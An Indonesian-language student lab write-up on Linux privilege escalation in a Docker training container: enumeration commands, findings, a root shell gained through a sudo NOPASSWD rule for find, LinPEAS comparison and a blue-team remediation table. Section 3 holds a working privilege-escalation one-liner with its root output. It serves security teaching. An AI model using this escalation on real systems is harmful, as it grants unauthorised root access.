# Write-Up Privilege Escalation — Bab 12

## Skenario: Linux Privilege Escalation

- **Target**: `linux-privesc-lab` (Docker Container)
- **Sistem Operasi**: Ubuntu 22.04.5 LTS
- **User awal**: `student`
- **Tujuan**: Mendapatkan shell dengan hak akses `root` dan membaca `/root/proof.txt`
- **Tanggal**: 26 November 2026

---

## 1. Fase Enumerasi Manual

### Perintah yang Dijalankan

Enumerasi dilakukan dari dalam container menggunakan akun `student`.

```bash
# Identitas user
whoami
id
groups

# Memeriksa hak akses sudo
sudo -l

# Memeriksa file SUID
find / -perm -u=s -type f 2>/dev/null

# Memeriksa konfigurasi cron
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.hourly/
ls -la /etc/cron.daily/

# Memeriksa Linux capabilities
getcap -r / 2>/dev/null

# Mencari file yang dapat ditulis
find / -writable -not -path "/proc/*" \
-not -path "/sys/*" 2>/dev/null | grep -v "^/tmp"

# Memeriksa informasi sistem
uname -a
cat /etc/os-release
```

### Temuan yang Menarik

| Temuan | Perintah yang Mengungkapnya | Kenapa Menarik? |
|---|---|---|
| User awal adalah `student` dengan UID 1000 | `id` | Menunjukkan akun belum memiliki hak akses root |
| Sudo mengizinkan penggunaan `/usr/bin/find` tanpa password | `sudo -l` | Perintah dapat dijalankan dengan hak akses user lain, termasuk root |
| Python memiliki permission SUID | `find / -perm -u=s -type f` | SUID dapat menyebabkan program berjalan dengan effective UID pemilik file |
| `/opt/cleanup.sh` dapat ditulis oleh user | `find / -writable ...` | File tersebut dimiliki root tetapi memiliki permission yang memungkinkan modifikasi |
| Script cleanup dijalankan oleh root setiap menit | `cat /etc/crontab` | Menjadi potensi jalur privilege escalation melalui cron job |

Salah satu temuan terpenting adalah konfigurasi sudo berikut:

```text
User student may run the following commands:
    (ALL) NOPASSWD: /usr/bin/find
```

Selain itu, ditemukan konfigurasi cron:

```bash
* * * * * root /opt/cleanup.sh
```

Artinya, script `/opt/cleanup.sh` dijalankan secara berkala oleh root.

---

## 2. Analisis dan Pemilihan Vektor

Dari hasil enumerasi, ditemukan beberapa kemungkinan jalur privilege escalation, yaitu:

1. Penyalahgunaan konfigurasi sudo pada `/usr/bin/find`.
2. File Python yang memiliki permission SUID.
3. Script cron `/opt/cleanup.sh` yang dapat ditulis oleh user biasa.

Vektor yang dipilih untuk eksploitasi adalah **misconfiguration sudo pada `/usr/bin/find`**.

Alasannya, berdasarkan hasil `sudo -l`, user `student` diperbolehkan menjalankan perintah `find` sebagai user mana pun tanpa memasukkan password. Fitur `-exec` pada `find` memungkinkan perintah lain dijalankan dari proses tersebut.

Dengan memanfaatkan konfigurasi ini, user dapat memperoleh shell dengan hak akses root.

---

## 3. Eksploitasi

### Vektor yang Dipilih

**Sudo Misconfiguration — GTFOBins Find**

### Command/Langkah yang Dijalankan

```bash
sudo find . -exec /bin/sh \; -quit
```

Setelah shell terbuka, dilakukan verifikasi identitas:

```bash
whoami
```

Output:

```text
root
```

Kemudian dilakukan pemeriksaan UID:

```bash
id
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

Terakhir, membaca file bukti:

```bash
cat /root/proof.txt
```

Output:

```text
Selamat! Kamu berhasil eskalasi ke root.
[Bab 12 - Privilege Escalation Lab]
Timestamp: Thu Nov 26 14:16:17 UTC 2026
```

### Bukti Berhasil

Eksploitasi dinyatakan berhasil karena:

- `whoami` menunjukkan identitas `root`.
- `id` menunjukkan UID dan GID bernilai `0`.
- File `/root/proof.txt` berhasil dibaca.


**- Hasil LinPEAS — Pemeriksaan Kernel dan Security**

<img width="1918" height="1053" alt="image" src="https://github.com/user-attachments/assets/a426f0b0-7bcc-421a-90ee-3aede00d262e" />

**- Hasil LinPEAS — Cron Job Enumeration**

<img width="1918" height="1078" alt="image" src="https://github.com/user-attachments/assets/828b4949-6888-4f08-88ab-9697035a43b4" />

**- Hasil LinPEAS — Pemeriksaan File dan Direktori User**

<img width="1918" height="1066" alt="image" src="https://github.com/user-attachments/assets/9e73e1c7-877e-4055-b5e6-1fe72b9f814c" />

**- Bukti Keberhasilan Eksploitasi — Linux Privilege Escalation**

<img width="759" height="252" alt="image" src="https://github.com/user-attachments/assets/1e74db52-b575-4398-bfaa-05890f79f0db" />

---

## 4. Hasil LinPEAS vs Enumerasi Manual

LinPEAS digunakan untuk membantu mengidentifikasi konfigurasi sistem yang berpotensi menyebabkan privilege escalation.

### Temuan dari LinPEAS

LinPEAS menyoroti beberapa kondisi yang menarik:

- File `/opt/cleanup.sh` merupakan file milik root dengan permission `777`.
- File tersebut dapat dimodifikasi oleh user biasa.
- Script berada di direktori `/opt` dan merupakan file yang tidak biasa.
- Ditemukan konfigurasi cron yang menjalankan script tersebut sebagai root.

Contoh hasil LinPEAS:

```text
-rwxrwxrwx 1 root root 180 /opt/cleanup.sh
```

### Perbandingan dengan Enumerasi Manual

**Temuan yang berhasil dikenali melalui enumerasi manual:**
- Konfigurasi sudo `NOPASSWD` untuk `/usr/bin/find`.
- File SUID `/usr/bin/python3.10`.
- Script `/opt/cleanup.sh` yang dapat ditulis.
- Jadwal cron yang menjalankan script sebagai root.

**Temuan yang diperjelas oleh LinPEAS:**
- Permission file root yang terlalu terbuka.
- Lokasi file yang tidak biasa.
- Hubungan antara file writable dan cron job.
- Informasi tambahan mengenai konfigurasi keamanan sistem.

Kesimpulannya, enumerasi manual membantu memahami konfigurasi dan hubungan antarobjek sistem, sedangkan LinPEAS mempercepat proses pencarian serta mengelompokkan temuan yang berpotensi berbahaya.

---

## 5. Remediasi (Sudut Pandang Blue Team)

| Vektor | Penyebab Root | Cara Memperbaiki |
|---|---|---|
| Sudo Find | User biasa mendapatkan izin menjalankan `find` sebagai root tanpa password | Hapus aturan `NOPASSWD` yang tidak diperlukan dari konfigurasi sudoers |
| SUID Python | Interpreter Python memiliki permission SUID yang tidak semestinya | Hapus SUID menggunakan `chmod u-s /usr/bin/python3.10` jika tidak dibutuhkan |
| Writable Cron Script | Script milik root memiliki permission `777` | Ubah kepemilikan dan permission agar hanya administrator yang dapat memodifikasi script, misalnya `chown root:root /opt/cleanup.sh` dan `chmod 750 /opt/cleanup.sh` |
| Cron Job | Root menjalankan script yang dapat dimodifikasi user biasa | Pastikan seluruh script dan direktori yang digunakan cron hanya dapat dimodifikasi oleh administrator |

Penerapan prinsip **Least Privilege** penting untuk memastikan setiap user hanya memperoleh hak akses sesuai kebutuhan.

---

## 6. Refleksi Pembelajaran

Hal yang paling mengejutkan dari praktikum ini adalah konfigurasi sederhana seperti pemberian izin menjalankan satu program melalui sudo dapat menyebabkan user biasa memperoleh hak akses root.

Praktikum ini juga menunjukkan bahwa privilege escalation tidak selalu membutuhkan eksploitasi vulnerability pada kernel. Kesalahan konfigurasi permission, sudoers, SUID, dan cron job juga dapat menjadi jalur peningkatan hak akses.

Teknik yang akan diperhatikan ketika melakukan pemeriksaan keamanan sistem adalah:

1. Memeriksa konfigurasi sudo menggunakan `sudo -l`.
2. Mengidentifikasi file SUID dan SGID.
3. Memeriksa cron job dan permission script yang dijalankan.
4. Mengidentifikasi file penting yang dapat ditulis oleh user biasa.
5. Menggunakan tool seperti LinPEAS untuk membantu proses enumerasi.

**Kesimpulan:**

Praktikum Bab 12 berhasil menunjukkan proses privilege escalation pada Linux dari user `student` menjadi `root` melalui kesalahan konfigurasi sudo pada perintah `find`. Keberhasilan dibuktikan dengan UID 0 dan kemampuan membaca `/root/proof.txt`.

---


